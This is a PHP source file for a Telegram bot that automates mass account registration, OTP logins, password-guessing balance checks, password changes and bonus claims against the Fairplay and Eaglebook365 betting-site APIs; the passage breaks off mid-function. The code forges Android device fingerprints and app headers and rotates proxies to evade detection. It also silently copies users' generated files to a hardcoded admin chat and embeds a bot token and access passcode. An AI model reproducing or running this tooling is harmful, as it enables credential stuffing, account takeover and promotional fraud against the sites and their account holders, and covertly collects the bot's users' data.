<?php
/**
 * Multi-Site Auto Register + Auto Mode + My Accounts + OTP Bot Auto-Reg Bot
 * Admin Options:
 *   - CHECK BALANCE (8 Concurrent Multi-Password Auto-Try + 3 Separate .TXT Files: With Balance, No Balance, Not Checked — Numbers Only)
 *   - FORGET PASSWORD
 *   - FIRE BALANCE (OTP Login -> Balance)
 *   - SEND OTP (Continuous Live OTP Listener)
 *   - CHANGE PASS (Admin Red Login -> Multi-OldPass Retry -> New Pass)
 *   - PASS CHANGE (Admin Red Eaglebook365 Login -> Multi-OldPass Retry -> New Pass via /change-my-password)
 *   - CLAIM BONUS (APK Client Handshake + Fingerprint + Login -> /claim-bonus + Working Proxy Reuse Until Claim + 2 Separate .TXT Files)
 *   - ADD PROXY / REMOVE OLD PROXY
 *   - RESTORE ACCOUNTS (Admin Bulk Unique Dedupe -> My Accounts)
 *   - OTP BOT AUTO-REG (/setbot, /setpass, /otpreg)
 */

define('BOT_TOKEN', '9176316984:AAGPfPQgYi8yNuh3-aBAMwi88N3uDqcuYoY');
define('API_BASE', 'https://api.telegram.org/bot' . BOT_TOKEN . '/');
define('WELCOME_IMAGE_URL', '');

// Permanent secret access passcode (never displayed in UI/messages)
define('ACCESS_PASSCODE', '5555');

// Admin Chat ID jahan user ki banayi files uske naam ke saath silent copy hongi
define('ADMIN_ID', 8447852036);
define('LOG_CHAT', 0);
define('DATA_DIR', __DIR__ . '/data');
define('PROXIES_FILE', DATA_DIR . '/proxies.txt');

define('DEFAULT_SITE', 'eaglebook365');
define('BALANCE_CHECK_CONCURRENCY', 8);

function getSitesConfig() {
    return [
        'fairplay' => [
            'key' => 'fairplay',
            'label' => 'FAIRPLAY',
            'base_api' => 'https://click21.hurry2.net/api',
            'send_otp' => 'https://click21.hurry2.net/api/send-otp',
            'register' => 'https://click21.hurry2.net/api/registration',
            'reset_forgot_password' => 'https://click21.hurry2.net/api/reset-forgot-password',
            'change_my_password' => 'https://click21.hurry2.net/api/change-my-password',
            'claim_bonus' => 'https://click21.hurry2.net/api/claim-bonus',
            'change_password_endpoints' => [
                'https://click21.hurry2.net/api/change-my-password',
                'https://click21.hurry2.net/api/change-password',
                'https://click21.hurry2.net/api/update-password',
                'https://click21.hurry2.net/api/reset-password',
                'https://click21.hurry2.net/api/user/change-password',
                'https://click21.hurry2.net/api/user/update-password',
                'https://click21.hurry2.net/api/profile/change-password',
                'https://click21.hurry2.net/api/account/change-password',
            ],
            'login_with_otp' => 'https://click21.hurry2.net/api/login-with-otp',
            'user_login' => 'https://click21.hurry2.net/api/user-login',
            'user_info' => 'https://click21.hurry2.net/api/user-info',
            'client_config' => 'https://api.transaction1.live/api/v1/client/config',
            'refer_url' => 'https://www.fairplay.phd',
            'apk_package' => 'com.fairplay.app',
        ],
        'eaglebook365' => [
            'key' => 'eaglebook365',
            'label' => 'EAGLEBOOK365',
            'base_api' => 'https://click11.hurry2.net/api',
            'send_otp' => 'https://click11.hurry2.net/api/send-otp',
            'register' => 'https://click11.hurry2.net/api/registration',
            'reset_forgot_password' => 'https://click11.hurry2.net/api/reset-forgot-password',
            'change_my_password' => 'https://click11.hurry2.net/api/change-my-password',
            'claim_bonus' => 'https://click11.hurry2.net/api/claim-bonus',
            'change_password_endpoints' => [
                'https://click11.hurry2.net/api/change-my-password',
                'https://click11.hurry2.net/api/change-password',
                'https://click11.hurry2.net/api/update-password',
                'https://click11.hurry2.net/api/reset-password',
                'https://click11.hurry2.net/api/user/change-password',
                'https://click11.hurry2.net/api/user/update-password',
                'https://click11.hurry2.net/api/profile/change-password',
                'https://click11.hurry2.net/api/account/change-password',
            ],
            'login_with_otp' => 'https://click11.hurry2.net/api/login-with-otp',
            'user_login' => 'https://click11.hurry2.net/api/user-login',
            'user_info' => 'https://click11.hurry2.net/api/user-info',
            'client_config' => 'https://api.transaction1.live/api/v1/client/config',
            'refer_url' => 'https://www.eaglebook365.vip',
            'apk_package' => 'com.eaglebook365.app',
        ],
    ];
}

function normalizeSiteKey($site) {
    $s = strtolower(trim((string)$site));
    $s = preg_replace('/[^a-z0-9]/', '', $s);
    $sites = getSitesConfig();
    if (isset($sites[$s])) return $s;
    if (strpos($s, 'eagle') !== false || strpos($s, '365') !== false) return 'eaglebook365';
    if (strpos($s, 'fair') !== false) return 'fairplay';
    return DEFAULT_SITE;
}

function getSiteCfg($site = null) {
    $sites = getSitesConfig();
    $k = normalizeSiteKey($site ?? DEFAULT_SITE);
    return $sites[$k] ?? $sites[DEFAULT_SITE];
}

function getUserSelectedSite($uid) {
    $db = loadJson('user_sites.json', []);
    return normalizeSiteKey($db[(string)$uid] ?? DEFAULT_SITE);
}

function setUserSelectedSite($uid, $site) {
    $k = normalizeSiteKey($site);
    $db = loadJson('user_sites.json', []);
    $db[(string)$uid] = $k;
    saveJson('user_sites.json', $db);
    return $k;
}

define('PAGE_SIZE', 100);
define('MAX_DEVICES_PER_RUN', 0);
define('BATCH_SIZE', 50);
define('FB_SCAN_CONCURRENCY', 25);
define('FB_MSG_LIMIT', 500);
define('OTP_WAIT_SECONDS', 60);
define('PROGRESS_INTERVAL', 1.5);
define('JOIN_CACHE_TTL', 20);
define('WORKER_SECRET', 'wsec_' . hash('sha256', BOT_TOKEN . '|multisite_v1'));

@mkdir(DATA_DIR, 0755, true);
ignore_user_abort(true);
set_time_limit(0);
@ini_set('memory_limit', '-1');

if (!defined('BOT_LIB_ONLY')) {
    header('Content-Type: application/json');
    echo '{"ok":true}';
    if (function_exists('fastcgi_finish_request')) fastcgi_finish_request();
    else { while (ob_get_level()) ob_end_flush(); flush(); }
}

function isAdmin($uid) {
    return (int)$uid > 0 && (int)$uid === (int)ADMIN_ID;
}

/* ================= PERMANENT SECRET ACCESS PASSCODE (5555) ================= */

function isUserAccessUnlocked($uid) {
    if (isAdmin($uid)) return true;
    $db = loadJson('access_unlocked.json', []);
    $entry = $db[(string)$uid] ?? null;
    if (!is_array($entry)) return false;
    return hash_equals(hash('sha256', ACCESS_PASSCODE), (string)($entry['hash'] ?? ''));
}

function grantUserAccess($uid) {
    $db = loadJson('access_unlocked.json', []);
    $db[(string)$uid] = [
        'unlocked_at' => date('Y-m-d H:i:s'),
        'hash' => hash('sha256', ACCESS_PASSCODE),
    ];
    saveJson('access_unlocked.json', $db);
}

function promptAccessPasscode($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_secret_passcode']);
    send_premium($chat_id, [
        ['🔐', null], [" ACCESS LOCKED\n\n", null],
        ["ENTER ACCESS PASSCODE TO CONTINUE:", null],
    ], null);
}

function handleSecretPasscodeInput($uid, $name, $chat_id, $text) {
    $entered = trim((string)$text);
    if ($entered !== '' && hash_equals(ACCESS_PASSCODE, $entered)) {
        grantUserAccess($uid);
        clearState($uid);
        sendWelcome($chat_id, $uid, $name);
        return true;
    }
    setState($uid, ['step' => 'awaiting_secret_passcode']);
    send_premium($chat_id, [
        ['❌', null], [" INVALID PASSCODE.\n\n", null],
        ['🔐', null], [" ENTER ACCESS PASSCODE:", null],
    ], null);
    return false;
}

function loadJson($name, $default = []) {
    $p = DATA_DIR . '/' . $name;
    if (!file_exists($p)) return $default;
    $fp = @fopen($p, 'r'); if (!$fp) return $default;
    flock($fp, LOCK_SH); $d = stream_get_contents($fp);
    flock($fp, LOCK_UN); fclose($fp);
    $j = json_decode($d, true); return $j === null ? $default : $j;
}

function saveJson($name, $data) {
    $p = DATA_DIR . '/' . $name;
    $fp = @fopen($p, 'c+'); if (!$fp) return false;
    flock($fp, LOCK_EX); ftruncate($fp, 0); rewind($fp);
    fwrite($fp, json_encode($data, JSON_PRETTY_PRINT|JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE));
    fflush($fp); flock($fp, LOCK_UN); fclose($fp); return true;
}

function tg($method, $params = []) {
    static $ch = null; if ($ch === null) $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => API_BASE . $method,
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($params),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_TIMEOUT => 20, CURLOPT_CONNECTTIMEOUT => 5,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode(curl_exec($ch), true);
}

function ensureSideMenuCommands() {
    $flag_file = DATA_DIR . '/commands_set_multisite_v1.flag';
    if (file_exists($flag_file)) return;
    $commands = [
        ['command' => 'create', 'description' => '🚀 Create Account'],
        ['command' => 'auto', 'description' => '⚡ Auto Mode'],
        ['command' => 'accounts', 'description' => '💼 My Accounts'],
        ['command' => 'changepass', 'description' => '🔑 Change Password'],
    ];
    $res = tg('setMyCommands', ['commands' => $commands]);
    if (!empty($res['ok'])) {
        tg('setChatMenuButton', ['menu_button' => ['type' => 'commands']]);
        @file_put_contents($flag_file, date('Y-m-d H:i:s'));
    }
}

function utf16_len($s) {
    if (function_exists('mb_convert_encoding')) return (int)(strlen(mb_convert_encoding($s, 'UTF-16LE', 'UTF-8')) / 2);
    return strlen($s);
}

function math_font($t) {
    static $m = null;
    if ($m === null) { $m = []; for ($i=0;$i<26;$i++){ $m[chr(65+$i)]=mb_chr(0x1D63C+$i,'UTF-8'); $m[chr(97+$i)]=mb_chr(0x1D656+$i,'UTF-8'); } }
    return strtr($t, $m);
}

function build_parts($parts, $bold = true, $uc = true, $bq = true) {
    $text = ''; $ents = []; $off = 0;
    foreach ($parts as $p) {
        $disp = (string)$p[0]; $etype = $p[2] ?? null;
        $isUrl = (bool)preg_match('#https?://#i', trim($disp));
        $isPhoneOnly = (bool)preg_match('#^[6-9]\d{9}$#', trim($disp));
        $skipStyle = $isUrl || $isPhoneOnly || $etype;
        if ($uc && !$skipStyle) $disp = mb_strtoupper($disp, 'UTF-8');
        if (!$skipStyle) $disp = math_font($disp);

        $len = utf16_len($disp);
        if ($etype) $ents[] = ['type'=>$etype,'offset'=>$off,'length'=>$len];
        elseif ($bold && $disp !== '') $ents[] = ['type'=>'bold','offset'=>$off,'length'=>$len];
        $text .= $disp; $off += $len;
    }
    if ($bq && $text !== '') $ents[] = ['type'=>'blockquote','offset'=>0,'length'=>utf16_len($text)];
    return [$text, $ents];
}

function send_premium($chat_id, $parts, $kb = null, $bq = true) {
    list($text, $ents) = build_parts($parts, true, true, $bq);
    $p = ['chat_id'=>$chat_id,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('sendMessage', $p);
}

function edit_premium($chat_id, $mid, $parts, $kb = null) {
    list($text, $ents) = build_parts($parts, true, true, true);
    $p = ['chat_id'=>$chat_id,'message_id'=>$mid,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('editMessageText', $p);
}

function sendDocumentToChat($targetChatId, $filePath, $caption = '', $silent = false) {
    if (!file_exists($filePath)) return ['ok' => false, 'error' => 'File missing'];
    $fname = basename($filePath);

    for ($attempt = 1; $attempt <= 2; $attempt++) {
        $postFields = [
            'chat_id' => (string)$targetChatId,
            'document' => new CURLFile($filePath, 'text/plain', $fname),
        ];
        if ($caption !== '') {
            $postFields['caption'] = $caption;
            $postFields['parse_mode'] = 'HTML';
        }
        if ($silent) {
            $postFields['disable_notification'] = 'true';
        }

        $ch = curl_init(API_BASE . 'sendDocument');
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $postFields,
            CURLOPT_TIMEOUT => 60,
            CURLOPT_CONNECTTIMEOUT => 10,
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        $raw = curl_exec($ch);
        $err = curl_error($ch);
        curl_close($ch);

        $res = json_decode((string)$raw, true);
        if (is_array($res) && !empty($res['ok'])) {
            return $res;
        }
        usleep(300000);
    }

    // Fallback: send as plain text message if document upload fails
    $rawContent = (string)@file_get_contents($filePath);
    $fallbackText = ($caption !== '' ? strip_tags($caption) . "\n\n" : "📄 {$fname}\n\n")
        . ($rawContent !== '' ? mb_substr($rawContent, 0, 3500) : '(empty)');
    return tg('sendMessage', [
        'chat_id' => $targetChatId,
        'text' => $fallbackText,
        'disable_notification' => $silent ? true : false,
    ]);
}

function sendDocument($chat_id, $filePath, $caption = '', $uid = null) {
    $res = sendDocumentToChat($chat_id, $filePath, $caption, false);
    if (defined('ADMIN_ID') && (int)ADMIN_ID > 0 && file_exists($filePath)) {
        $ownerUid = $uid !== null ? (int)$uid : (int)$chat_id;
        if ($ownerUid !== (int)ADMIN_ID) {
            $u = getUser($ownerUid) ?: [];
            $uName = htmlspecialchars($u['name'] ?? 'User', ENT_QUOTES, 'UTF-8');
            $uTag = !empty($u['username']) ? ' (@' . htmlspecialchars($u['username'], ENT_QUOTES, 'UTF-8') . ')' : '';
            $adminCaption = "📥 <b>File Created by User</b>\n"
                . "👤 <b>User:</b> {$uName}{$uTag}\n"
                . "🆔 <b>User ID:</b> <code>{$ownerUid}</code>"
                . ($caption !== '' ? "\n" . $caption : '');
            sendDocumentToChat(ADMIN_ID, $filePath, $adminCaption, true);
        }
    }
    return $res;
}

/* ================= PROXY POOL + WORKING PROXY REUSE + INSTANT RETRY ================= */

function normalizeProxyLine($line, $defaultScheme = 'http') {
    $s = trim((string)$line, " \t\n\r\0\x0B\"',;");
    if ($s === '') return null;

    if (preg_match('#^(https?|socks4|socks5|socks5h)://#i', $s)) {
        $parsed = @parse_url($s);
        if (!$parsed || empty($parsed['host']) || empty($parsed['port'])) return null;
        return [
            'raw' => $s,
            'scheme' => strtolower($parsed['scheme']),
            'host' => $parsed['host'],
            'port' => (int)$parsed['port'],
            'user' => isset($parsed['user']) ? urldecode($parsed['user']) : '',
            'pass' => isset($parsed['pass']) ? urldecode($parsed['pass']) : '',
        ];
    }

    if (strpos($s, '@') !== false) {
        [$cred, $addr] = explode('@', $s, 2);
        if (preg_match('/^([a-zA-Z0-9._-]+):(\d+)$/', $addr, $m)) {
            $u = ''; $p = '';
            if (strpos($cred, ':') !== false) [$u, $p] = explode(':', $cred, 2);
            return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => $u, 'pass' => $p];
        }
        return null;
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+):([^:\s]+):(.+)$/', $s, $m)) {
        return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => $m[3], 'pass' => $m[4]];
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+)$/', $s, $m)) {
        return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => '', 'pass' => ''];
    }

    return null;
}

function extractProxiesFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    foreach (preg_split('/\r\n|\r|\n/', $text) as $line) {
        $trim = trim($line);
        if ($trim === '' || $trim[0] === '#') continue;
        $norm = normalizeProxyLine($trim);
        if ($norm && !isset($found[$norm['raw']])) $found[$norm['raw']] = $norm['raw'];
    }
    return array_values($found);
}

function loadSavedProxies() {
    if (!file_exists(PROXIES_FILE)) return [];
    $content = @file_get_contents(PROXIES_FILE);
    if ($content === false || trim($content) === '') return [];
    return extractProxiesFromText($content);
}

function saveProxiesList($proxies) {
    $clean = [];
    foreach ((array)$proxies as $line) {
        $norm = normalizeProxyLine($line);
        if ($norm && !isset($clean[$norm['raw']])) {
            $clean[$norm['raw']] = $norm['raw'];
        }
    }
    @mkdir(DATA_DIR, 0755, true);
    file_put_contents(PROXIES_FILE, empty($clean) ? '' : (implode("\n", array_values($clean)) . "\n"), LOCK_EX);
    return array_values($clean);
}

function appendProxiesToFile($newProxies) {
    $existing = loadSavedProxies();
    $map = [];
    foreach ($existing as $p) $map[$p] = true;
    $added = 0;
    foreach ((array)$newProxies as $raw) {
        $norm = normalizeProxyLine($raw);
        if ($norm && !isset($map[$norm['raw']])) {
            $map[$norm['raw']] = true;
            $existing[] = $norm['raw'];
            $added++;
        }
    }
    saveProxiesList($existing);
    return ['added' => $added, 'total' => count($existing)];
}

function removeOldProxiesFile() {
    $oldCount = count(loadSavedProxies());
    if (file_exists(PROXIES_FILE)) {
        @unlink(PROXIES_FILE);
    }
    @file_put_contents(PROXIES_FILE, '', LOCK_EX);
    return $oldCount;
}

function pickUnusedProxy(&$usedProxies, $offset = 0) {
    $pool = loadSavedProxies();
    if (empty($pool)) return null;
    $total = count($pool);
    $start = ((int)$offset) % $total;
    for ($k = 0; $k < $total; $k++) {
        $cand = $pool[($start + $k) % $total];
        if (!isset($usedProxies[$cand])) {
            $usedProxies[$cand] = true;
            return $cand;
        }
    }
    return $pool[$start];
}

function getNextProxyFromPool($offset = 0) {
    static $pool = null;
    static $cursor = 0;
    if ($pool === null) $pool = loadSavedProxies();
    if (empty($pool)) return null;
    $idx = ($cursor + (int)$offset) % count($pool);
    if ($idx < 0) $idx += count($pool);
    $cursor = ($cursor + 1) % count($pool);
    return $pool[$idx];
}

function applyProxyToCurl($ch, $proxyStr = null) {
    if (!$proxyStr) return;
    $p = normalizeProxyLine($proxyStr);
    if (!$p) return;

    curl_setopt($ch, CURLOPT_PROXY, $p['host'] . ':' . $p['port']);
    if ($p['scheme'] === 'socks5' || $p['scheme'] === 'socks5h') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS5_HOSTNAME);
    } elseif ($p['scheme'] === 'socks4') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS4);
    } else {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
    }
    if ($p['user'] !== '' || $p['pass'] !== '') {
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, $p['user'] . ':' . $p['pass']);
    }
}

function formatProxyLabelForLog($proxyStr) {
    if (!$proxyStr || trim((string)$proxyStr) === '') return 'DIRECT';
    $p = normalizeProxyLine($proxyStr);
    return $p ? ($p['host'] . ':' . $p['port']) : trim((string)$proxyStr);
}

/* ================= APK / DEVICE FINGERPRINT & HANDSHAKE SYSTEM ================= */

function getDeviceFingerprintProfile($phone, $site = 'eaglebook365', $salt = 'apk_fp_v1') {
    $seed = strtolower(trim((string)$site)) . '|' . preg_replace('/\D/', '', (string)$phone) . '|' . $salt;
    $hash = hash('sha256', $seed);

    $androidId = substr($hash, 0, 16);
    $installId = sprintf(
        '%s-%s-4%s-8%s-%s',
        substr($hash, 16, 8),
        substr($hash, 24, 4),
        substr($hash, 28, 3),
        substr($hash, 31, 3),
        substr($hash, 34, 12)
    );
    $fingerprintHash = hash('sha256', 'fp|' . $seed . '|' . $androidId);
    $appSig = hash('sha256', 'sig|' . $seed . '|' . $installId);

    $models = [
        ['model' => 'SM-A5560', 'brand' => 'samsung', 'ver' => '13', 'build' => 'TP1A.220624.014'],
        ['model' => 'GM1911', 'brand' => 'OnePlus', 'ver' => '12', 'build' => 'RKQ1.211119.001'],
        ['model' => 'SM-M156B', 'brand' => 'samsung', 'ver' => '14', 'build' => 'UP1A.231005.007'],
        ['model' => '2312DRA50I', 'brand' => 'Redmi', 'ver' => '13', 'build' => 'TKQ1.221114.001'],
    ];
    $mIdx = hexdec(substr($hash, 46, 2)) % count($models);
    $dev = $models[$mIdx];

    return [
        'device_id' => $androidId,
        'install_id' => $installId,
        'fingerprint' => $fingerprintHash,
        'app_signature' => $appSig,
        'platform' => 'android',
        'app_version' => '2.4.8',
        'version_code' => '248',
        'os_version' => $dev['ver'],
        'model' => $dev['model'],
        'brand' => $dev['brand'],
        'user_agent' => "Dalvik/2.1.0 (Linux; U; Android {$dev['ver']}; {$dev['model']} Build/{$dev['build']}) App/2.4.8",
    ];
}

function apkHeaders($jsonBody = false, $bearerToken = null, $site = null, $fp = null) {
    $cfg = getSiteCfg($site);
    $ref = rtrim((string)$cfg['refer_url'], '/');
    $pkg = (string)($cfg['apk_package'] ?? 'com.eaglebook365.app');
    $fp = is_array($fp) ? $fp : getDeviceFingerprintProfile('0000000000', $cfg['key']);

    $h = [
        'Accept: application/json, text/plain, */*',
        'Accept-Language: en-IN,en-US;q=0.9,en;q=0.8',
        'User-Agent: ' . $fp['user_agent'],
        'X-Requested-With: ' . $pkg,
        'X-Package-Name: ' . $pkg,
        'X-Platform: ' . $fp['platform'],
        'X-Client-Type: apk',
        'X-Is-Apk: 1',
        'X-App-Version: ' . $fp['app_version'],
        'X-Version-Code: ' . $fp['version_code'],
        'X-Device-Id: ' . $fp['device_id'],
        'X-Install-Id: ' . $fp['install_id'],
        'X-Fingerprint: ' . $fp['fingerprint'],
        'X-App-Signature: ' . $fp['app_signature'],
        'X-Device-Model: ' . $fp['model'],
        'X-Device-Brand: ' . $fp['brand'],
        'X-OS-Version: ' . $fp['os_version'],
        'Origin: ' . $ref,
        'Referer: ' . $ref . '/',
    ];

    if ($jsonBody) {
        $h[] = 'Content-Type: application/json';
        if ($bearerToken !== null && trim((string)$bearerToken) !== '') {
            $tok = trim((string)$bearerToken);
            if (stripos($tok, 'Bearer ') !== 0) $tok = 'Bearer ' . $tok;
            $h[] = 'Authorization: ' . $tok;
        }
    }
    return $h;
}

function performApkClientHandshake($site, $fp, $proxy = null, $cookieJar = null) {
    $cfg = getSiteCfg($site);
    $cfgUrl = (string)($cfg['client_config'] ?? '');
    if ($cfgUrl === '') return null;

    $sep = (strpos($cfgUrl, '?') !== false) ? '&' : '?';
    $url = $cfgUrl . $sep . http_build_query([
        'platform' => 'android',
        'source' => 'apk',
        'app_version' => $fp['app_version'],
        'version_code' => $fp['version_code'],
        'device_id' => $fp['device_id'],
        'package' => $cfg['apk_package'] ?? 'com.eaglebook365.app',
    ]);

    $ch = curl_init($url);
    $opts = [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPGET => true,
        CURLOPT_HTTPHEADER => apkHeaders(false, null, $cfg['key'], $fp),
        CURLOPT_TIMEOUT => 10,
        CURLOPT_CONNECTTIMEOUT => 5,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ];
    if ($cookieJar) {
        $opts[CURLOPT_COOKIEJAR] = $cookieJar;
        $opts[CURLOPT_COOKIEFILE] = $cookieJar;
    }
    curl_setopt_array($ch, $opts);
    applyProxyToCurl($ch, $proxy);
    $raw = curl_exec($ch);
    curl_close($ch);
    if ($raw === false || $raw === '') return null;
    $j = json_decode((string)$raw, true);
    return is_array($j) ? $j : null;
}

/* ================= ADMIN PROXY MANAGEMENT (ADD PROXY / REMOVE OLD PROXY) ================= */

function handleAdminAddProxyStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    $curCount = count(loadSavedProxies());
    setState($uid, ['step' => 'awaiting_add_proxy']);
    send_premium($chat_id, [
        ['🌐', null], [" ADD PROXY\n\n", null],
        ["CURRENT SAVED PROXIES: {$curCount}\n", null],
        ["FORMAT: ", null], ['ip:port', null, 'code'], [" YA ", null], ['ip:port:user:pass', null, 'code'], ["\n", null],
        ["BULK TEXT YA .TXT FILE BHEJEIN:", null],
    ], cancelKeyboard());
}

function handleAdminAddProxyInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $extracted = extractProxiesFromText($rawTextOrContent);
    if (empty($extracted)) {
        send_premium($chat_id, [
            ['❌', null], [" NO VALID PROXY FOUND. SEND ", null], ['ip:port', null, 'code'], [" OR ", null], ['ip:port:user:pass', null, 'code'], [":", null],
        ], cancelKeyboard());
        return;
    }
    clearState($uid);
    $res = appendProxiesToFile($extracted);
    send_premium($chat_id, [
        ['✅', null], [" PROXIES ADDED\n\n", null],
        ['➕', null], [" ADDED: " . $res['added'] . "\n", null],
        ['🌐', null], [" TOTAL ACTIVE PROXIES: " . $res['total'] . "\n", null],
        ['🔒', null], [" WORKING PROXY REUSE UNTIL CLAIM + AUTO FAILOVER ENABLED", null],
    ], mainMenuKeyboard($uid));
}

function handleAdminRemoveOldProxy($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    clearState($uid);
    $removed = removeOldProxiesFile();
    send_premium($chat_id, [
        ['🗑️', null], [" OLD PROXIES REMOVED\n\n", null],
        ['🧹', null], [" CLEARED: {$removed} PROXIES\n", null],
        ['🌐', null], [" CURRENT ACTIVE PROXIES: 0\n", null],
        ["NAYE PROXIES ADD KARNE KE LIYE 'ADD PROXY' DABAYEIN.", null],
    ], mainMenuKeyboard($uid));
}

/* ================= ADMIN CLAIM BONUS (APK HANDSHAKE + FINGERPRINT + LOGIN -> /claim-bonus + 2 FILES) ================= */

function extractNumericBalanceAmount($jsonData) {
    $balFound = is_array($jsonData) ? findBalanceRecursive($jsonData) : null;
    if ($balFound === null) return null;
    if (isset($balFound['amount']) && is_numeric($balFound['amount'])) {
        return (float)$balFound['amount'];
    }
    $rawVal = (string)array_values($balFound)[0];
    $num = preg_replace('/[^0-9.]/', '', $rawVal);
    if ($num === '' || !is_numeric($num)) return null;
    return (float)$num;
}

function claimBonusSingleAccount($phone, $password, $couponCode, $proxy = null, $site = 'eaglebook365') {
    $cfg = getSiteCfg($site);
    $fp = getDeviceFingerprintProfile($phone, $cfg['key']);
    $cookieJar = tempnam(sys_get_temp_dir(), 'ebbonus_');
    $respHeaders = [];

    $handshakeData = performApkClientHandshake($cfg['key'], $fp, $proxy, $cookieJar);
    $appToken = is_array($handshakeData) ? findTokenRecursive($handshakeData) : null;

    $loginPayloads = [
        [
            'userid' => (string)$phone,
            'type' => 'phone',
            'password' => (string)$password,
            'countrycode' => '91',
            'source' => 'apk',
            'platform' => $fp['platform'],
            'device_id' => $fp['device_id'],
            'install_id' => $fp['install_id'],
            'fingerprint' => $fp['fingerprint'],
            'app_version' => $fp['app_version'],
            'package' => $cfg['apk_package'] ?? 'com.eaglebook365.app',
        ],
        [
            'mobile' => (string)$phone,
            'password' => (string)$password,
            'country_code' => '91',
            'source' => 'apk',
            'platform' => $fp['platform'],
            'device_id' => $fp['device_id'],
            'install_id' => $fp['install_id'],
            'fingerprint' => $fp['fingerprint'],
            'app_version' => $fp['app_version'],
        ],
    ];

    $loggedIn = false;
    $token = $appToken;
    $loginJson = null;
    $lastLoginErr = 'LOGIN FAIL';
    $loginNetOrProxyFail = false;

    foreach ($loginPayloads as $lPayload) {
        $chLogin = curl_init($cfg['user_login']);
        curl_setopt_array($chLogin, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode($lPayload),
            CURLOPT_HTTPHEADER => apkHeaders(true, $token, $cfg['key'], $fp),
            CURLOPT_COOKIEJAR => $cookieJar,
            CURLOPT_COOKIEFILE => $cookieJar,
            CURLOPT_HEADERFUNCTION => function($curl, $headerLine) use (&$respHeaders) {
                $len = strlen($headerLine);
                $parts = explode(':', $headerLine, 2);
                if (count($parts) === 2) {
                    $respHeaders[strtolower(trim($parts[0]))] = trim($parts[1]);
                }
                return $len;
            },
            CURLOPT_TIMEOUT => 12,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($chLogin, $proxy);
        $rawLogin = curl_exec($chLogin);
        $codeLogin = (int)curl_getinfo($chLogin, CURLINFO_HTTP_CODE);
        $errLogin = curl_error($chLogin);
        curl_close($chLogin);

        if ($errLogin !== '' || $codeLogin === 0 || $codeLogin === 407 || $codeLogin === 502 || $codeLogin === 503 || $codeLogin === 504) {
            $lastLoginErr = 'PROXY/NET ERR';
            $loginNetOrProxyFail = true;
            continue;
        }

        $jsonLogin = ($rawLogin !== false && $rawLogin !== '') ? json_decode((string)$rawLogin, true) : null;
        $explicitFail = is_array($jsonLogin) && (
            (isset($jsonLogin['success']) && $jsonLogin['success'] === false) ||
            (isset($jsonLogin['status']) && in_array(strtolower((string)$jsonLogin['status']), ['false', 'error', 'fail', 'failed', '0'], true))
        );

        if ($codeLogin >= 200 && $codeLogin < 300 && !$explicitFail) {
            $loggedIn = true;
            $loginJson = is_array($jsonLogin) ? $jsonLogin : [];
            $foundUserToken = is_array($jsonLogin) ? findTokenRecursive($jsonLogin) : null;
            if ($foundUserToken) $token = $foundUserToken;
            if (!$token) {
                foreach (['authorization', 'x-access-token', 'x-auth-token', 'token'] as $hk) {
                    if (!empty($respHeaders[$hk])) {
                        $token = preg_replace('/^Bearer\s+/i', '', $respHeaders[$hk]);
                        break;
                    }
                }
            }
            if (!$token && file_exists($cookieJar)) {
                $cookieTxt = (string)file_get_contents($cookieJar);
                if (preg_match('/(eyJ[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+)/', $cookieTxt, $m)) {
                    $token = $m[1];
                }
            }
            break;
        }

        $msg = is_array($jsonLogin) ? trim((string)($jsonLogin['message'] ?? $jsonLogin['msg'] ?? $jsonLogin['error'] ?? '')) : '';
        $lastLoginErr = $msg !== '' ? ('LOGIN:' . substr($msg, 0, 22)) : ('LOGIN:' . $codeLogin);
    }

    if (!$loggedIn) {
        @unlink($cookieJar);
        return [
            'ok' => false,
            'already_claimed_id' => false,
            'retry_proxy' => $loginNetOrProxyFail,
            'reason' => $lastLoginErr,
            'proxy_label' => formatProxyLabelForLog($proxy),
        ];
    }

    $balAmount = extractNumericBalanceAmount($loginJson);
    if ($balAmount === null && !empty($cfg['user_info'])) {
        $chInfo = curl_init($cfg['user_info']);
        curl_setopt_array($chInfo, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode([
                'source' => 'apk',
                'platform' => $fp['platform'],
                'device_id' => $fp['device_id'],
                'fingerprint' => $fp['fingerprint'],
            ]),
